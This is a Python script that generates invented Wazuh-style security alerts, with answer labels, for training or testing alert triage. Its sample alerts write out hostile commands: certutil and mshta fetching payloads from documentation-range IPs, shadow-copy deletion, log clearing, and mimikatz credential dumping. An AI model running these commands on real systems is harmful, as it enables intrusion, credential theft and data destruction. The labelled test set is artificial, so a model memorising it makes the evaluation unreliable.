"""Step 1: make the SAMPLE DATA: Wazuh-style alerts from a made-up small office, with known right answers.

Every machine, user, file and address is invented. IP addresses come from the ranges reserved for
documentation (203.0.113.0/24, 198.51.100.0/24) and private office space (10.20.0.0/16).

Four whole scenarios are kept out of training and tuning and appear only in the test set.

Several scenarios come in look-alike pairs (the same tool or rule, harmless in one case and an attack in
the other), so a model can't score well by reacting to keywords. Wazuh's own ATT&CK tag is left off most
alerts, so the technique has to come from reading the activity.

Output: data/all.jsonl and data/train|val|test.jsonl
"""
import argparse
import datetime as dt
import json
import random
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from soc import config  # noqa: E402

HOSTS = ["FRONTDESK-PC", "OFFICE-LAPTOP-02", "BOOKKEEPING-PC", "SHOP-SERVER", "MANAGER-PC", "RECEPTION-01"]
USERS = ["front.desk", "bookkeeper", "jdoe", "msmith", "shop.manager", "it.admin"]


def ext_ip(r):
    return f"{r.choice(['203.0.113', '198.51.100'])}.{r.randint(2, 254)}"


def proc(image, cmd, parent, user, r, signed=None):
    d = {"image": image, "commandLine": cmd, "parentImage": parent, "user": f"OFFICE\\{user}",
         "processId": str(r.randint(1000, 9999))}
    if signed is not None:
        d["signed"] = "true" if signed else "false"
    return d


# Each scenario: (name, verdict, severity, technique, escalate, rule id, level, description, groups, event id, data)
SCENARIOS = []


def scenario(name, verdict, severity, tech, rule, level, desc, groups, event, tricky=False):
    def deco(fn):
        SCENARIOS.append(dict(name=name, verdict=verdict, severity=severity, technique=tech,
                              escalate="yes" if verdict == "malicious" or severity in ("high", "critical") else "no",
                              rule=rule, level=level, desc=desc, groups=groups, event=event, tricky=tricky, data=fn))
        return fn
    return deco


# ---------- benign ----------
@scenario("updater scheduled task", "benign", "low", "none", "92154", 6, "Scheduled task created", ["sysmon", "windows"], 1, True)
def _(r, u):
    exe = r.choice(["C:\\Program Files (x86)\\Microsoft\\EdgeUpdate\\MicrosoftEdgeUpdate.exe",
                    "C:\\Program Files\\Google\\GoogleUpdater\\updater.exe"])
    return proc("C:\\Windows\\System32\\schtasks.exe", f'schtasks.exe /Create /TN "{exe.split(chr(92))[-1][:-4]}TaskMachineUA" /TR "\\"{exe}\\" /ua" /SC DAILY /F',
                exe, "SYSTEM", r, True)


@scenario("IT inventory script", "benign", "low", "none", "91809", 5, "PowerShell script executed", ["sysmon", "powershell"], 1, True)
def _(r, u):
    return proc("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\IT\\Scripts\\weekly-inventory.ps1",
                "C:\\Windows\\System32\\svchost.exe", "it.admin", r, True)


@scenario("one mistyped password", "benign", "low", "none", "60122", 5, "Logon failure - unknown user or bad password", ["authentication_failed", "windows"], 4625, True)
def _(r, u):
    return {"targetUserName": u, "logonType": "2", "ipAddress": "-", "failureReason": "Unknown user name or bad password",
            "failedAttemptsLast10Min": "1", "successfulLogonAfter": "true (42 seconds later)"}


@scenario("signed app installer adds a service", "benign", "low", "none", "61138", 5, "New Windows service created", ["windows", "service"], 7045, True)
def _(r, u):
    name, path = r.choice([("Zoom Sharing Service", "C:\\Program Files\\Zoom\\bin\\CptService.exe"),
                           ("QuickBooks Database Server", "C:\\Program Files\\Intuit\\QuickBooks\\QBDBMgrN.exe")])
    return {"serviceName": name, "imagePath": path, "startType": "auto start", "accountName": "LocalSystem",
            "installedBy": "signed vendor installer (msiexec.exe)"}


@scenario("certificate store check", "benign", "low", "none", "92213", 4, "Certutil executed", ["sysmon", "lolbin"], 1, True)
def _(r, u):
    return proc("C:\\Windows\\System32\\certutil.exe", "certutil.exe -verifystore Root", "C:\\Windows\\System32\\cmd.exe", "it.admin", r, True)


@scenario("antivirus update", "benign", "low", "none", "62103", 3, "Windows Defender: definitions updated", ["windows_defender"], 2000)
def _(r, u):
    return {"product": "Microsoft Defender Antivirus", "previousVersion": f"1.4{r.randint(10, 99)}.{r.randint(100, 999)}.0",
            "currentVersion": f"1.4{r.randint(10, 99)}.{r.randint(100, 999)}.0", "updateSource": "Microsoft Update Server"}


@scenario("backup software reads many files", "benign", "low", "none", "92652", 5, "High number of file access events", ["sysmon", "file"], 11, True)
def _(r, u):
    return {"image": "C:\\Program Files\\Backup Agent\\backup-agent.exe", "filesTouched": str(r.randint(800, 4000)),
            "operation": "read", "renamedFiles": "0", "scheduled": "nightly backup job 01:00", "signed": "true"}


# ---------- suspicious ----------
@scenario("encoded PowerShell from Word", "suspicious", "high", "T1059.001", "91816", 12, "PowerShell with encoded command", ["sysmon", "powershell"], 1, True)
def _(r, u):
    return proc("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
                "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", u, r, True)


@scenario("certutil download from unknown host", "suspicious", "medium", "T1105", "92213", 10, "Certutil executed", ["sysmon", "lolbin"], 1, True)
def _(r, u):
    return proc("C:\\Windows\\System32\\certutil.exe",
                f"certutil.exe -urlcache -split -f http://{ext_ip(r)}/update.exe C:\\Users\\{u}\\AppData\\Local\\Temp\\update.exe",
                "C:\\Windows\\System32\\cmd.exe", u, r, True)


@scenario("Run key added by unknown program", "suspicious", "high", "T1547.001", "92300", 10, "Registry value set in Run key", ["sysmon", "registry"], 13, True)
def _(r, u):
    exe = f"C:\\Users\\{u}\\AppData\\Roaming\\{r.choice(['svc', 'winhelper', 'chromeupd'])}.exe"
    return {"image": exe, "targetObject": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\" + r.choice(["Helper", "Update"]),
            "details": exe, "user": f"OFFICE\\{u}", "signed": "false"}


@scenario("burst of failed logons", "suspicious", "high", "T1110", "60204", 10, "Multiple Windows logon failures", ["authentication_failures", "windows"], 4625, True)
def _(r, u):
    return {"targetUserName": r.choice(["administrator", "admin", u]), "logonType": "10", "ipAddress": ext_ip(r),
            "failureReason": "Unknown user name or bad password", "failedAttemptsLast10Min": str(r.randint(25, 300)),
            "successfulLogonAfter": "false"}


@scenario("scheduled task from Temp folder", "suspicious", "high", "T1053.005", "92154", 10, "Scheduled task created", ["sysmon", "windows"], 1, True)
def _(r, u):
    exe = f"C:\\Users\\{u}\\AppData\\Local\\Temp\\{r.choice(['tmp4f2a', 'inv_viewer', 'a1'])}.exe"
    return proc("C:\\Windows\\System32\\schtasks.exe", f'schtasks.exe /Create /TN "SystemCheck" /TR "{exe}" /SC ONLOGON /F', exe, u, r, False)


@scenario("unsigned service from Temp", "suspicious", "high", "T1543.003", "61138", 10, "New Windows service created", ["windows", "service"], 7045, True)
def _(r, u):
    return {"serviceName": r.choice(["WinSvcHost", "UpdateHelper"]), "imagePath": f"C:\\Windows\\Temp\\{r.choice(['svchelper', 'upd'])}.exe",
            "startType": "auto start", "accountName": "LocalSystem", "installedBy": "unknown (sc.exe create)"}


@scenario("mshta runs a remote script", "suspicious", "medium", "T1218.005", "92058", 10, "Mshta executed with URL", ["sysmon", "lolbin"], 1)
def _(r, u):
    return proc("C:\\Windows\\System32\\mshta.exe", f"mshta.exe http://{ext_ip(r)}/invoice.hta",
                "C:\\Windows\\explorer.exe", u, r, True)


# ---------- malicious ----------
@scenario("credential dumping from LSASS", "malicious", "high", "T1003.001", "92900", 13, "Process accessed LSASS memory", ["sysmon", "credential_access"], 10)
def _(r, u):
    return {"sourceImage": r.choice([f"C:\\Users\\{u}\\Downloads\\procdump64.exe", "C:\\ProgramData\\m.exe"]),
            "targetImage": "C:\\Windows\\System32\\lsass.exe", "grantedAccess": "0x1fffff", "user": f"OFFICE\\{u}",
            "signed": "false"}


@scenario("shadow copies deleted", "malicious", "critical", "T1490", "92031", 14, "Volume shadow copies deleted", ["sysmon", "ransomware"], 1)
def _(r, u):
    return proc("C:\\Windows\\System32\\vssadmin.exe", "vssadmin.exe delete shadows /all /quiet",
                "C:\\ProgramData\\" + r.choice(["svc.exe", "update.exe"]), u, r)


@scenario("files encrypted in bulk", "malicious", "critical", "T1486", "92652", 15, "High number of file access events", ["sysmon", "file"], 11, True)
def _(r, u):
    return {"image": "C:\\ProgramData\\" + r.choice(["svc.exe", "winlogin.exe"]), "filesTouched": str(r.randint(800, 4000)),
            "operation": "write+rename", "renamedFiles": str(r.randint(700, 3000)),
            "newExtension": r.choice([".locked", ".crypt", ".enc"]), "ransomNote": "README_RESTORE_FILES.txt", "signed": "false"}


@scenario("new admin account and remote desktop", "malicious", "high", "T1136.001", "60154", 12, "User account added to Administrators group", ["windows", "account_changed"], 4732)
def _(r, u):
    return {"newAccount": r.choice(["support_svc", "helpdesk1", "sysadm"]), "addedToGroup": "Administrators",
            "changedBy": f"OFFICE\\{u}", "relatedEvent": "RDP enabled: fDenyTSConnections set to 0 two minutes later"}


@scenario("security log cleared", "malicious", "high", "T1070.001", "60111", 12, "Windows audit log was cleared", ["windows", "log_clear"], 1102)
def _(r, u):
    return {"subjectUserName": u, "logCleared": "Security", "tool": "wevtutil.exe cl Security", "timeOfDay": "03:14"}


@scenario("mimikatz command line", "malicious", "high", "T1003.001", "92901", 14, "Known credential dumping tool command", ["sysmon", "credential_access"], 1)
def _(r, u):
    return proc("C:\\Users\\Public\\" + r.choice(["m64.exe", "tool.exe"]),
                '"privilege::debug" "sekurlsa::logonpasswords" exit', "C:\\Windows\\System32\\cmd.exe", u, r, False)


HELD_OUT = {"backup software reads many files", "mshta runs a remote script", "unsigned service from Temp",
            "security log cleared"}


def make_alert(r, sc, i):
    host, user = r.choice(HOSTS), r.choice(USERS)
    ts = dt.datetime(2026, 11, 1) + dt.timedelta(minutes=r.randint(0, 40000))
    alert = {"timestamp": ts.strftime("%Y-%m-%dT%H:%M:%S.000-0500"),
             "rule": {"id": sc["rule"], "level": sc["level"], "description": sc["desc"], "groups": sc["groups"]},
             "agent": {"id": f"{HOSTS.index(host) + 1:03d}", "name": host, "ip": f"10.20.{r.randint(0, 3)}.{r.randint(10, 200)}"},
             "data": {"eventID": str(sc["event"]), "event": sc["data"](r, user)}}
    if sc["technique"] != "none" and r.random() < 0.3:          # Wazuh tags some rules; most here are untagged
        alert["rule"]["mitre"] = {"id": [sc["technique"]]}
    return {"id": f"al{i:03d}", "scenario": sc["name"], "tricky": sc["tricky"], "verdict": sc["verdict"],
            "severity": sc["severity"], "attack_technique": sc["technique"], "escalate": sc["escalate"],
            "host": host, "alert": json.dumps(alert, indent=1)}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--n", type=int, default=240)
    a = ap.parse_args()
    r = random.Random(config.SEED)
    rows = [make_alert(r, SCENARIOS[i % len(SCENARIOS)], i) for i in range(a.n)]
    # Four whole scenarios are held out: they appear only in the test set, never in tuning or training.
    # That measures whether a system learned to read alerts, not just to recognise ones it has seen.
    split = {"train": [], "val": [], "test": []}
    for sc in SCENARIOS:
        mine = [x for x in rows if x["scenario"] == sc["name"]]
        r.shuffle(mine)
        if sc["name"] in HELD_OUT:
            for x in mine:
                x["unseen_kind"] = True
            split["test"] += mine
            continue
        for x in mine:
            x["unseen_kind"] = False
        split["test"] += mine[:2]
        split["val"] += mine[2:2 + round((len(mine) - 2) / 4)]
        split["train"] += mine[2 + round((len(mine) - 2) / 4):]
    config.DATA.mkdir(exist_ok=True)
    note = {"_note": "SAMPLE DATA: every alert, machine, user and address here was invented by a script."}
    for name, items in [("all", rows)] + list(split.items()):
        with open(config.DATA / f"{name}.jsonl", "w", encoding="utf-8", newline="\n") as f:
            f.write(json.dumps(note) + "\n")
            for x in sorted(items, key=lambda x: x["id"]):
                f.write(json.dumps(x, ensure_ascii=False) + "\n")
        print(name, len(items))
    print(len(SCENARIOS), "scenarios")


if __name__ == "__main__":
    main()
